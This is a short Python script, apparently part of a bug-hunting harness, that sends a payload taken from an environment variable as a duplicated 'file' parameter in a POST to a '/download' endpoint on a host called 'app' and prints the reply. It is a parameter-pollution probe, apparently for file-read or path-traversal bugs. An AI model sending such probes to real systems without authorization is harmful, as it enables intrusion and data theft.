import http.client
import os
from urllib.parse import quote_plus

payload = os.environ["BUGHUNTER_PAYLOAD"]
body = "file=" + quote_plus(payload) + "&file=hello.txt&x=1"
connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("POST", "/download", body=body, headers={"Content-Type": "application/x-www-form-urlencoded"})
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.close()
